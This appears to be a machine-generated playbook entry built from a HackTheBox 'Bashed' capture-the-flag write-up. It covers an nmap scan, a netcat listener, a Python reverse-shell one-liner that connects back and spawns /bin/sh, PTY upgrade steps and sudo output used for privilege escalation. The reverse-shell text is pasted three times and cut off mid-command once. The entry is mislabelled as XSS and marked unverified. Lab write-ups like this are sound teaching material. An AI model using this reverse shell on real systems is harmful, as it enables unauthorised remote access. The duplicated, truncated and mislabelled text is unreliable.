# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5342196C62B91B01`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Bashed/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Bashed/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTFs
**Difficulty:** 

## Description

FIRST: Let's upgrade the webshell to an interactive reverse shell: On the local terminal, write nc -lvnp 1234 to listen for connections Enter the following command in the webshell: Thanks to this blog python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' Replace {target_ip} with your vpn ip To upgrade the shell, put python -c 'import pty;pty.spawn("/bin/bash");' into the new shell Then, exit netcat with CRTL-Z and run stty raw -echo locally Now, reenter your session with fg Set your terminal emulator to xterm with export

## Concept

FIRST: Let's upgrade the webshell to an interactive reverse shell: On the local terminal, write nc -lvnp 1234 to listen for connections Enter the following command in the webshell: Thanks to this blog python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' Replace {target_ip} with your vpn ip To upgrade the shell, put python -c 'import pty;pty.spawn("/bin/bash");' into the new shell Then, exit netcat with CRTL-Z and run stty raw -echo locally Now, reenter your session with fg Set your terminal emulator to xterm with export

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- privesc

## Tools

nmap, nikto, netcat, python, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Bashed.nmap

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-23 05:01 EST
Nmap scan report for {target_ip}
Host is up (0.051s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Arrexel's Development Site

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.87 seconds

### privilege_escalation: privesc

FIRST: Let's upgrade the webshell to an interactive reverse shell: On the local terminal, write nc -lvnp 1234 to listen for connections Enter the following command in the webshell: Thanks to this blog python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' Replace {target_ip} with your vpn ip To upgrade the shell, put python -

Documented artifact:
Matching Defaults entries for www-data on bashed:
env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on bashed:
(scriptmanager : scriptmanager) NOPASSWD: ALL

**Expected:** shows us that theres a scripts directory that only scriptmanager can access we definitely want to switch to that user.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Bashed/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Bashed/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
